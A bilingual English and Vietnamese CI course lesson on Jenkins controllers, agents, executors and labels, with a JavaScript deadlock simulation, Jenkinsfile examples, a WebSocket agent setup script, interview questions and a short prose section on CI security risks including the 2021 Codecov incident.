console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/syntax (agent, input, options)');

// 'xin' = enter an agent block (takes 1 executor), 'tra' = leave it
function chay(ten, executors, kichBan) {
  console.log(&#96;&#92;n== &#36;{ten} (&#36;{executors} executor nhãn linux)&#96;);
  let trong = executors;
  for (const [viec, moTa] of kichBan) {
    if (viec === 'xin') {
      if (trong === 0) {
        console.log(&#96;  &#36;{moTa}: xin executor, còn 0 -&gt; chờ&#96;);
        console.log('  KẸT: executor đang bị chính build này giữ, nó chỉ trả khi stage trên chạy xong');
        return;
      }
      trong--;
      console.log(&#96;  &#36;{moTa}: lấy 1 executor (còn trống &#36;{trong})&#96;);
    } else if (viec === 'tra') {
      trong++;
      console.log(&#96;  &#36;{moTa}: trả executor (còn trống &#36;{trong})&#96;);
    } else console.log(&#96;  &#36;{moTa} | build khác dùng được &#36;{trong} executor&#96;);
  }
  console.log('  XONG');
}

chay('A: agent ở đầu pipeline, stage con lại xin agent', 1, [
  ['xin', 'agent đầu pipeline'],
  ['xin', "stage('Test') agent riêng"],
]);
chay('B: duyệt tay bên trong steps', 1, [
  ['xin', 'agent đầu pipeline'],
  ['lam', 'test'],
  ['lam', 'input chờ người duyệt'],
  ['lam', 'deploy'],
  ['tra', 'hết pipeline'],
]);
chay('C: agent none, input đặt ở mức stage', 1, [
  ['xin', "stage('Test')"],
  ['lam', 'test'],
  ['tra', "stage('Test') xong"],
  ['lam', 'input chờ người duyệt'],
  ['xin', "stage('Deploy')"],
  ['lam', 'deploy'],
  ['tra', "stage('Deploy') xong"],
]);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/syntax (agent, input, options)

== A: agent ở đầu pipeline, stage con lại xin agent (1 executor nhãn linux)
  agent đầu pipeline: lấy 1 executor (còn trống 0)
  stage('Test') agent riêng: xin executor, còn 0 -&gt; chờ
  KẸT: executor đang bị chính build này giữ, nó chỉ trả khi stage trên chạy xong

== B: duyệt tay bên trong steps (1 executor nhãn linux)
  agent đầu pipeline: lấy 1 executor (còn trống 0)
  test | build khác dùng được 0 executor
  input chờ người duyệt | build khác dùng được 0 executor
  deploy | build khác dùng được 0 executor
  hết pipeline: trả executor (còn trống 1)
  XONG

== C: agent none, input đặt ở mức stage (1 executor nhãn linux)
  stage('Test'): lấy 1 executor (còn trống 0)
  test | build khác dùng được 0 executor
  stage('Test') xong: trả executor (còn trống 1)
  input chờ người duyệt | build khác dùng được 1 executor
  stage('Deploy'): lấy 1 executor (còn trống 0)
  deploy | build khác dùng được 0 executor
  stage('Deploy') xong: trả executor (còn trống 1)
  XONG</div>
<p>Reading the output: <em>lấy</em> = takes, <em>trả</em> = releases, <em>còn trống</em> = free, <em>KẸT</em> = stuck. <strong>A is a deadlock</strong>: the build holds the only slot and waits for that same slot. Even with 2 slots it can jam if two such builds run together. <strong>B</strong> does not jam but makes the whole team wait for one person to click. <strong>C</strong> frees the slot during approval, because according to the documentation a <em>stage-level</em> <code>input</code> pauses before entering that stage's <code>agent</code>. During that time the pipeline waits on the controller in a flyweight executor (see "Why not build on the controller").</p>
<p>Style C as a <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'linux' }
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Deploy thu') {
      input {
        message 'Deploy?'
      }
      agent { label 'linux' }
      steps {
        sh 'echo deploy-gia'
      }
    }
  }
}</code></pre>
<p>The price: the two stages may land on different machines, so files do not follow by themselves (remember <code>stash</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">lesson 1.1</a>).</p>
<p>A detail about <code>timeout</code>: whether the time spent waiting for a machine counts also depends on where <code>agent</code> is declared.</p>
<table>
<thead><tr><th>How it is written</th><th>Time waiting for an agent</th></tr></thead>
<tbody>
<tr><td>Pipeline-level <code>timeout</code>, <code>agent</code> also at the top of the pipeline</td><td>That wait for the agent is <strong>not</strong> counted</td></tr>
<tr><td>Pipeline-level <code>timeout</code>, <code>agent none</code> + an agent per stage</td><td>The time stages wait for machines is <strong>still inside</strong> the pipeline timeout</td></tr>
<tr><td><code>timeout</code> in the <code>options</code> of a <code>stage</code></td><td>It <strong>is</strong> counted</td></tr>
</tbody>
</table>
<p>To stop a stage waiting for a machine forever, put the timeout on the stage. If you use <code>agent none</code> with a pipeline-wide timeout, include queueing and approval time in the number.</p>

<h3>Step by step 4: see labels, the queue and a deadlock on your Jenkins</h3>
<p>You need <code>agent1</code> (label <code>linux</code>) and <code>agent2</code> (labels <code>linux ws</code>) both online. Create a Pipeline job named <code>jgc-label</code> and paste as "Pipeline script":</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'linux &amp;&amp; !ws' }
      steps {
        sh 'echo "node=$NODE_NAME executor=$EXECUTOR_NUMBER"'
      }
    }
    stage('Smoke') {
      agent { label 'ws' }
      steps {
        sh 'echo "node=$NODE_NAME executor=$EXECUTOR_NUMBER"'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> stage Test prints <code>node=agent1</code>, stage Smoke prints <code>node=agent2</code>, each with an executor number. Then stop agent2 (Ctrl+C) and click Build Now: Test still runs, Smoke waits and the queue gives a reason about agent2 being offline (it may name <code>‘agent2’</code> itself, although the Jenkinsfile asks for label <code>ws</code>). <strong>Done when:</strong> restarting agent2 makes the waiting build continue without another click.</p></div>
<p>Now create a deadlock on purpose, with an exit already built in:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux &amp;&amp; !ws' }
  stages {
    stage('Test') {
      options { timeout(time: 2, unit: 'MINUTES') }
      agent { label 'linux &amp;&amp; !ws' }
      steps {
        sh 'echo khong-bao-gio-toi-day'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson — on your machine you should see:</strong> the build starts, stage Test cannot run any command because <code>agent1</code>'s only slot is held by this very build; after about two minutes the stage timeout stops the build. <strong>Done when:</strong> the line <code>khong-bao-gio-toi-day</code> never appears in the log. Do not try this on a shared Jenkins.</p></div>

<h3>What if…</h3>
<ul>
<li><strong>What if an agent goes offline although the network is fine?</strong> Jenkins watches each node: disk space, free temporary space, swap (disk used as spare RAM), clock drift and response time. Outside the configured threshold, the node is taken offline. Read the reason on the node page before reconnecting.</li>
<li><strong>What if an agent dies mid-build?</strong> Assume neither that the work finished nor that nothing happened. For a deploy step, check the environment's real state before rerunning.</li>
<li><strong>What if the controller restarts?</strong> The whole team loses the UI and the queue pauses. The controller is a shared point of failure, so upgrades need a schedule (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-1-sao-luu-nang-cap">lesson 10.1</a>).</li>
</ul>

<h3>The attacker's view</h3>
<p>The rule to remember: <strong>a build can see everything its machine lets it see</strong>. Whoever can change a Jenkinsfile or a script it calls, including an npm package with an install script, can run commands on the agent.</p>
<ul>
<li>On the built-in node, "everything" is the whole controller.</li>
<li>On a shared fixed agent, the next build meets files, caches and processes left by the previous one.</li>
<li>A leaked inbound secret lets someone else connect as that node and receive builds meant for it. Never paste it into chat or tickets; if it leaks, delete that node and create a new one with a <strong>different name</strong> (keep the same labels, so no Jenkinsfile changes). Recreating it under the same name does not change the secret: Jenkins computes it (with HMAC, a keyed hash) from the <em>node name</em> and a key held by the controller, so whoever took it can still connect.</li>
<li>With SSH set to "Non verifying Verification Strategy" (no host key check), the controller no longer knows it is talking to the right machine.</li>
</ul>
<p>A real incident shows why CI machines are targets: according to <strong>Codecov's 2021</strong> official notice, the Bash Uploader script that many pipelines downloaded and ran had been altered to send CI environment variables, secrets included, elsewhere. Customers had to rotate all CI secrets. Lesson: separate agents by trust level, give secrets only to the stage that needs them, and do not run downloaded scripts unchecked. Isolating untrusted builds comes in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>.</p>

<h3>cuongthai.com: does one VPS need a controller and agents</h3>
<p>cuongthai.com already does one idea of this lesson by hand. Building images on the VPS that serves the site once got a build killed by the operating system for running out of RAM (exit 137) during parallel builds, and the build cache once swelled on the same disk as PostgreSQL. Images are now built on a home machine and the VPS only pulls and swaps. In Jenkins words: the machine holding what matters takes no build work, and a build machine's "slot count" must fit its RAM.</p>
<p>That does not yet justify running Jenkins: one person, one build machine, one hand-run script. A controller with agents pays off when many teams and many kinds of machine (Linux, Windows, machines inside a client's network) need an orderly queue and permissions.</p>

<h3>How companies do it</h3>
<ul>
<li>The built-in node has 0 executors. Every build runs on an agent.</li>
<li>Labels are an agreed, documented list based on machine capability.</li>
<li>The production deploy agent is separate, with its own label and "only build matching jobs".</li>
<li>A pipeline waiting for human approval holds no slot while it waits.</li>
<li>Disposable agents (containers, pods) are increasingly preferred to fixed machines (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">lesson 3.2</a>).</li>
<li>Interns often get a "build stuck in the queue" ticket. Order: read the reason, open the node page, compare labels, see who holds executors, then report to the Jenkins owner with evidence. Do not raise executor counts or re-enable the built-in node yourself.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (intern/fresher) "How do controller and agent differ?"</strong><br>Sample answer: "The controller keeps configuration, plugins, secrets and history and coordinates the queue. Agents run builds; each has some executors, and pipelines choose by label." Follow-up: "Why not build on the controller?" — builds there have the same file access as Jenkins itself, and compete for resources. Common mistake: answering only "so it is not slow" and skipping safety.</p>
<p><strong>2. (fresher) "A build stays pending. What do you check?"</strong><br>Sample answer: "The queue reason. No node with the label: fix the label; node offline: read its log; no free executor: see which build holds it." Follow-up: "Executors are idle but it still waits?" — they are idle on machines that do not match the expression, or that only accept matching jobs. Common mistake: clicking Build Now again and again.</p>
<p><strong>3. (1–2 years) "SSH agent or inbound agent?"</strong><br>Sample answer: "It depends on network direction. If the controller can reach a Linux machine, SSH, managed centrally. If the agent is behind NAT or an outbound-only firewall, inbound, preferably WebSocket since no extra port is opened." Follow-up: "Which secrets does each involve?" — an SSH key in Credentials plus the host key; or the node secret. Common mistake: thinking inbound means the controller calls into the agent.</p>
<p><strong>4. (3+ years) "The queue is long every Friday afternoon. What do you do?"</strong><br>Sample answer: "Measure first: waiting time per label, duration per stage, executors held by waiting stages. Then fix pipelines (agent none, caching, sensible parallelism), and only then add or autoscale agents." Follow-up: "Why not more executors per machine?" — shared CPU, RAM and ports; past the core count total throughput can drop. Common mistake: "give it 20 executors".</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>nodes.yaml</code>, change <code>agent1</code>'s labels to <code>[linux, node22]</code>. Guess what the <code>node22</code> line prints, then run <code>node 01-label.mjs</code>.</li>
<li>In <code>02-hang-doi.mjs</code>, set <code>moiGio = 30</code> and <code>phutMoiBuild = 8</code>. Work it out on paper before running.</li>
<li>In <code>03-giu-executor.mjs</code>, give scenario A 2 executors. Explain why it stops jamming, and when it still would.</li>
<li>Run <code>./04-hai-executor.sh</code> (remember <code>chmod +x</code>). Point to the output lines proving the smoke test lied.</li>
</ol>
<p><strong>Done when:</strong> step 1 prints "CHỜ: Waiting for next available executor on ‘node22’" instead of "There are no nodes"; step 2 prints 4 average busy executors; step 3 ends scenario A with XONG; in step 4 you can point to <code>200 /api/phong</code> and <code>SMOKE OK</code> in run 2.</p>
<p><strong>Hint for step 3:</strong> think of two A builds starting together, each taking one slot at the top of the pipeline.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Built-in node</span><span class="v">The controller acting as a build location; keep it at 0 executors.</span></div>
<div class="kv"><span class="k">Executor</span><span class="v">One slot for running work on a node.</span></div>
<div class="kv"><span class="k">Label</span><span class="v">User-defined text grouping agents by capability.</span></div>
<div class="kv"><span class="k">Inbound agent</span><span class="v">An agent that opens the connection to the controller, over TCP or WebSocket.</span></div>
<div class="kv"><span class="k">Host key</span><span class="v">Lets the controller be sure it reached the right SSH machine.</span></div>
<div class="kv"><span class="k">Queue</span><span class="v">Where builds wait for a matching executor.</span></div>
<div class="kv"><span class="k">Deadlock</span><span class="v">Work holding a resource while waiting for that same resource.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>The controller coordinates and keeps secrets; set the built-in node to 0 executors once agents exist.</li>
<li>SSH: the controller calls the agent. Inbound: the agent calls the controller; WebSocket needs no extra port.</li>
<li>Ask for machines by capability labels, combined with <code>!</code>, <code>&amp;&amp;</code> and <code>||</code>.</li>
<li>A waiting build always has a reason; read it before doing anything else.</li>
<li>An executor adds no CPU and isolates no port; overlap can turn a smoke test falsely green.</li>
<li>Hold an executor only while working: <code>agent none</code>, per-stage agents, stage-level <code>input</code>.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Why not build on the built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-agents/" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using agents</span><span class="lc-sub">SSH and inbound agents, node fields.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/nodes/" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Managing Nodes</span><span class="lc-sub">Executor counts and node monitoring.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/services/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Exposed Services and Ports</span><span class="lc-sub">The TCP agent port and WebSocket.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/remoting/blob/master/docs/inbound-agent.md" target="_blank" rel="noopener">
  <span class="lc-ico">📨</span>
  <span class="lc-body"><span class="lc-title">Remoting — Inbound agent</span><span class="lc-sub">agent.jar options, including @file secrets.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/ssh-agents-plugin/blob/main/doc/CONFIGURE.md" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">SSH Build Agents — Configure</span><span class="lc-sub">Launch sequence and host key strategies.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/platform-information/support-policy-java/" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Java Support Policy</span><span class="lc-sub">Which Java runs controllers and agents.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Nodes and Processes</span><span class="lc-sub">Label expression operators.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, input and timeout behaviour.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Node, executor, label as Jenkins defines them.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update</span><span class="lc-sub">The official account of the 2021 uploader compromise.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Bài 1.2 · Controller, agent, executor, label</span>
<h2>Controller chỉ nên điều phối; build chạy ở agent, trên một executor, được chọn bằng label</h2>
<p class="lead">Bài này trả lời: build của bạn thật sự chạy trên máy nào, máy đó nối với Jenkins theo chiều nào, và vì sao có lúc build nằm chờ mãi. Học xong, bạn thêm được một agent, viết được biểu thức label, đọc được lý do chờ trong hàng đợi và chọn số executor có cơ sở.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): bạn bấm Build Now, nửa tiếng sau build vẫn "pending" (đang chờ). Không có log lỗi nào vì chưa có dòng lệnh nào chạy. Người biết đọc hàng đợi mất vài phút để tìm ra nguyên nhân; người không biết thì bấm Build Now thêm ba lần và làm hàng đợi dài hơn.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-2-1-may-moi">GitHub Actions 2.1 — Một job là cả một cỗ máy</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">13.1 — Runner làm việc thế nào</a>: runner (máy chạy) tự kéo việc về, chạy rồi gửi log lên. Jenkins khác ở ba chỗ, cũng là ba phần của bài này: máy làm việc có thể được controller <em>gọi tới</em>, một máy chia thành nhiều suất chạy, và máy điều phối cũng có thể tự chạy build nếu bạn không cấm.</p></div>

<h3>Liên tưởng: tổng đài taxi</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller (bộ điều khiển) = tổng đài</span><span class="v">Nhận cuốc, xếp hàng, ghi sổ, giữ két. Tổng đài giỏi không tự lái xe.</span></div>
<div class="kv"><span class="k">Node (nút máy) = mỗi chiếc xe trong sổ</span><span class="v">Mọi máy chạy được việc, kể cả chỗ ngồi của tổng đài (built-in node).</span></div>
<div class="kv"><span class="k">Agent (máy làm việc) = xe có tài xế</span><span class="v">Node không phải controller, có một tiến trình nhỏ nối về tổng đài.</span></div>
<div class="kv"><span class="k">Executor (suất chạy) = ghế nhận khách</span><span class="v">Xe có 2 ghế thì chở được 2 cuốc cùng lúc, nhưng chung một động cơ.</span></div>
<div class="kv"><span class="k">Label (nhãn) = "xe 7 chỗ", "có ghế trẻ em"</span><span class="v">Khách nêu yêu cầu, tổng đài chọn xe khớp. Không đặt đích danh biển số.</span></div>
<div class="kv"><span class="k">Queue (hàng đợi) = bảng khách đang chờ</span><span class="v">Cuốc chưa có xe khớp còn ghế trống thì nằm đây, kèm lý do.</span></div>
</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller</span><span class="lz-v">Giao diện web, cấu hình, plugin, bí mật, lịch sử, hàng đợi. Built-in node nên có 0 executor.</span></div>
<div class="lz-layer"><span class="lz-k">Đường nối</span><span class="lz-v">SSH (controller gọi agent) hoặc inbound (agent gọi controller, qua TCP hoặc WebSocket).</span></div>
<div class="lz-layer"><span class="lz-k">agent1 · label linux</span><span class="lz-v">1 executor, một workspace (thư mục làm việc) cho mỗi build đang chạy.</span></div>
<div class="lz-layer"><span class="lz-k">agent2 · label linux docker</span><span class="lz-v">2 executor: hai build cùng lúc, chung CPU, RAM, đĩa, cổng mạng.</span></div>
</div>

<h3>Đường đi của một build, từng chặng</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Có tín hiệu</span><span class="lz-d">Người bấm, webhook hoặc lịch. Jenkins tạo một mục trong hàng đợi.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Ghép label</span><span class="lz-d">Controller tìm node khớp biểu thức label, đang online, còn executor trống.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Chiếm executor</span><span class="lz-d">Suất đó bị giữ cho tới khi ra khỏi khối agent, kể cả lúc chỉ đứng chờ.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Chạy trên agent</span><span class="lz-d">Lấy mã vào workspace, chạy các lệnh sh ngay trên máy đó. Phần Groovy điều khiển vẫn chạy trên controller.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Gửi về</span><span class="lz-d">Log và artifact (tệp kết quả) được lưu trên controller. Executor được trả.</span></div>
</div>
<p>Nhớ sơ đồ này thì khi build "đứng", bạn hỏi được đúng câu: nó kẹt ở chặng 2 (chưa có máy) hay chặng 4 (lệnh đang treo)? Chặng 2 thì chưa có log lệnh; chặng 4 thì log dừng ở một lệnh cụ thể.</p>

<h3>Vì sao không build trên controller</h3>
<p><strong>Built-in node</strong> (node dựng sẵn) là chính máy controller khi nó đóng vai nơi chạy build. Có ba lý do để không cho nó nhận việc.</p>
<ul>
<li><strong>An toàn.</strong> Tài liệu Controller Isolation viết: build chạy trên built-in node truy cập hệ tệp của controller ở <em>cùng mức</em> với tiến trình Jenkins. Nói đơn giản: một dòng <code>sh</code> trong Jenkinsfile đọc hoặc sửa được thứ Jenkins đọc hoặc sửa được, gồm cấu hình và kho bí mật trong JENKINS_HOME (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>).</li>
<li><strong>Giành tài nguyên.</strong> Một lần <code>npm ci</code> hay build ảnh nặng ăn CPU, RAM, đĩa của chính máy đang phục vụ giao diện và hàng đợi cho cả công ty.</li>
<li><strong>Chết chùm.</strong> Build làm đầy đĩa controller thì không chỉ build đó hỏng: Jenkins không ghi được lịch sử và cấu hình.</li>
</ul>
<p>Cách làm theo tài liệu: <strong>Manage Jenkins → Nodes → Built-In Node → Configure</strong>, đặt Number of executors = <strong>0</strong>. Thêm agent <em>trước</em>, vì không còn node nào có executor thì build không bắt đầu được. Bạn đã làm việc này ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>.</p>
<p><strong>"0 executor" không có nghĩa là controller không chạy gì.</strong> Với Pipeline, phần Groovy (đọc Jenkinsfile, quyết định bước tiếp theo) <em>luôn</em> chạy trên controller, kể cả khi built-in node có 0 executor. Nó dùng <strong>flyweight executor</strong> (suất nhẹ, không tính vào số executor). Chỉ các step nằm trong <code>node</code>/<code>agent</code>, như <code>sh</code>, mới chạy trên agent. Vì vậy với <code>agent none</code> + <code>input</code>, pipeline đang chờ <em>trên controller</em>, bằng suất nhẹ đó, và không giữ executor nào của agent.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller · suất nhẹ</span><span class="lz-v">Chạy Groovy của pipeline: stage, if, vòng lặp, script {}, và đứng chờ ở input.</span></div>
<div class="lz-layer"><span class="lz-k">Agent · 1 executor</span><span class="lz-v">Chạy các step cần máy làm việc: sh, checkout trong khối agent/node.</span></div>
</div>
<p>Hệ quả: đừng xử lý dữ liệu nặng bằng Groovy trong <code>script {}</code> (ví dụ đọc một tệp log hay JSON rất lớn rồi lặp từng dòng), kể cả khi khối đó nằm trong stage có agent: nó ăn CPU và RAM của controller. Hãy viết việc đó thành script và gọi bằng <code>sh</code> để nó chạy trên agent.</p>
<div class="callout warn"><p><strong>Đừng nhầm hai lớp bảo vệ.</strong> Jenkins có cơ chế Agent → Controller Access Control (chặn agent với tay ngược về controller), luôn bật từ bản 2.326. Nó bảo vệ controller khỏi <em>agent</em>. Nó không giúp gì khi build chạy ngay <em>trên</em> controller.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "lab một máy thôi, cho built-in chạy cho tiện".</strong> Thói quen này đi thẳng lên công ty: <code>agent any</code> sẽ rơi vào controller mà không ai để ý, vì build vẫn xanh. Cách tránh: đặt 0 executor ngay từ lab, và coi "build phải chờ vì không có agent" là hành vi đúng.</p></div>

<h3>Agent nối vào: SSH hoặc inbound</h3>
<p>Khác nhau quan trọng nhất là <strong>ai gọi ai</strong>, vì tường lửa quan tâm đúng điều đó.</p>
<table>
<thead><tr><th>Cách</th><th>Ai mở kết nối</th><th>Cần mở gì</th><th>Hợp khi</th></tr></thead>
<tbody>
<tr><td><strong>SSH</strong> (plugin SSH Build Agents)</td><td>Controller gọi tới agent</td><td>Agent nhận SSH từ controller</td><td>Máy Linux cố định mà controller với tới được</td></tr>
<tr><td><strong>Inbound qua TCP</strong></td><td>Agent gọi controller</td><td>Một cổng TCP riêng trên controller</td><td>Hệ thống cũ đã mở sẵn cổng này</td></tr>
<tr><td><strong>Inbound qua WebSocket</strong></td><td>Agent gọi controller</td><td>Chỉ địa chỉ HTTP(S) của Jenkins</td><td>Agent nằm sau NAT hoặc tường lửa chỉ cho đi ra</td></tr>
</tbody>
</table>
<p><strong>Inbound</strong> (đi vào, nhìn từ phía controller) hay được gọi bằng tên cũ <strong>JNLP</strong>; tên giao thức qua TCP hiện vẫn là <code>JNLP4-connect</code>. <strong>NAT</strong> là kiểu mạng mà máy bên trong gọi ra được nhưng bên ngoài không gọi thẳng vào được, như điện thoại sau Wi-Fi quán. <strong>WebSocket</strong> là kết nối hai chiều giữ lâu, mở đầu bằng HTTP (↪ <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-2-websocket">Networking 9.2</a>). Còn khoá SSH thì ↪ <a href="/courses/linux-bash/learn?lessonSlug=lnx-9-3-ssh">Linux 9.3</a>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">SSH · 1</span><span class="lz-t">Controller mở SSH</span><span class="lz-d">Dùng khoá riêng cất trong Credentials, và kiểm host key (khoá nhận dạng máy) của agent.</span></div>
<div class="lz-step"><span class="lz-k">SSH · 2</span><span class="lz-t">Chép và chạy</span><span class="lz-d">Controller chép tệp remoting.jar sang rồi khởi động nó bằng Java trên agent.</span></div>
<div class="lz-step"><span class="lz-k">Inbound · 1</span><span class="lz-t">Chạy agent.jar</span><span class="lz-d">Trên máy agent, bạn (hoặc dịch vụ hệ thống) chạy java -jar agent.jar với tên node và secret.</span></div>
<div class="lz-step"><span class="lz-k">Inbound · 2</span><span class="lz-t">Controller nhận</span><span class="lz-d">Secret đúng thì node chuyển sang online và bắt đầu nhận build.</span></div>
</div>
<p>Cả hai cách đều cần <strong>Java trên agent</strong>, dù dự án của bạn là Node.js. Theo trang chính sách Java (đọc ngày 08/12/2026), controller và agent chạy được trên Java 21 hoặc 25. JDK để chạy tiến trình agent độc lập với JDK bạn dùng để build dự án Java. Bạn có thể gặp hướng dẫn cũ ghi Java 8; đừng làm theo.</p>
<p>Về cổng TCP: tài liệu Exposed Services cho biết dịch vụ nhận agent qua TCP tắt sẵn ở phần lớn gói cài, riêng ảnh Docker để sẵn cổng 50000. Dùng WebSocket thì không phải mở thêm cổng nào. Compose của lab không công bố cổng 50000.</p>

<h3>Chạy thử từng bước 1: thêm agent2 nối ngược vào qua WebSocket</h3>
<p>Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>. Bạn dùng lại ảnh <code>agent</code> đã build (đã có Java, Node, curl) để chạy thêm một container làm agent2.</p>
<ol>
<li><strong>Manage Jenkins → Nodes → New Node</strong>, tên <code>agent2</code>, Permanent Agent. Number of executors: 1. Remote root directory: <code>/home/jenkins/agent2</code>. Labels: <code>linux ws</code> (hai nhãn, cách nhau bằng dấu cách).</li>
<li>Launch method: "Launch agent by connecting it to the controller", bật tuỳ chọn WebSocket, lưu lại. Mở trang của <code>agent2</code>: Jenkins hiện lệnh kết nối kèm <em>secret</em> (mã bí mật riêng của node này).</li>
<li>Lưu tệp sau thành <code>jgc-lab/lab/agent2.sh</code>.</li>
</ol>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chạy BÊN TRONG container: agent tự gọi tới controller qua WebSocket
set -euo pipefail
mkdir -p "$HOME/agent2" &amp;&amp; cd "$HOME/agent2"
read -rsp 'Dán secret của node agent2 rồi Enter: ' secret; echo
umask 077
printf '%s' "$secret" &gt; secret-file
curl -fsSO http://jenkins:8080/jnlpJars/agent.jar
exec java -jar agent.jar -url http://jenkins:8080/ -name agent2 &#92;
  -secret @secret-file -webSocket -workDir "$HOME/agent2"</code></pre>
<pre><code class="language-bash">cd jgc-lab/lab
docker compose run --rm --no-deps --user jenkins &#92;
  -v "$PWD/agent2.sh:/agent2.sh:ro" --entrypoint bash agent /agent2.sh</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker và không có Jenkins) — trên máy bạn, cần thấy:</strong> script hỏi secret và không hiện chữ bạn dán; log của agent.jar báo đã kết nối; danh sách node hiện <code>agent2</code> online. Cửa sổ terminal bị chiếm vì agent đang chạy ở đó; Ctrl+C thì node chuyển offline. <strong>Đạt khi:</strong> <code>agent2</code> online mà bạn không mở thêm cổng nào trong <code>compose.yaml</code>. Nếu báo không tìm thấy <code>java</code>, chạy <code>echo $JAVA_HOME</code> trong ảnh và gọi java bằng đường dẫn đầy đủ.</p></div>
<p>Hai chi tiết đáng học trong script. Secret được đọc bằng <code>read -s</code> nên không nằm trong lịch sử shell. Nó được đưa cho Java bằng <code>-secret @secret-file</code> (dấu <code>@</code> nghĩa là "đọc giá trị từ tệp"), nên cũng không hiện trong danh sách tiến trình. (Script đã qua <code>shellcheck</code>.)</p>
<p>Địa chỉ <code>http://jenkins:8080/</code> chỉ chấp nhận được vì hai container nói chuyện trong mạng riêng trên máy bạn. Ra khỏi máy thì phải là HTTPS.</p>

<h3>Label: nói cần gì, đừng nói cần máy nào</h3>
<p>Mỗi node mang một hoặc nhiều nhãn. Pipeline xin theo nhãn: <code>agent { label 'linux &amp;&amp; docker' }</code>. Thay máy mới chỉ cần gắn đúng nhãn, không phải sửa hàng chục Jenkinsfile. Đặt nhãn theo <em>khả năng</em> (<code>linux</code>, <code>node22</code>, <code>docker</code>, <code>deploy-prod</code>), không theo tên người hay số phòng.</p>
<p><strong>Mỗi node còn tự mang một nhãn trùng tên của nó</strong>, nên <code>label 'agent2'</code> chạy được dù bạn không gõ nhãn đó ở đâu. Ví dụ node <code>agent2</code> được gắn <code>linux docker</code>:</p>
<div class="kv-grid">
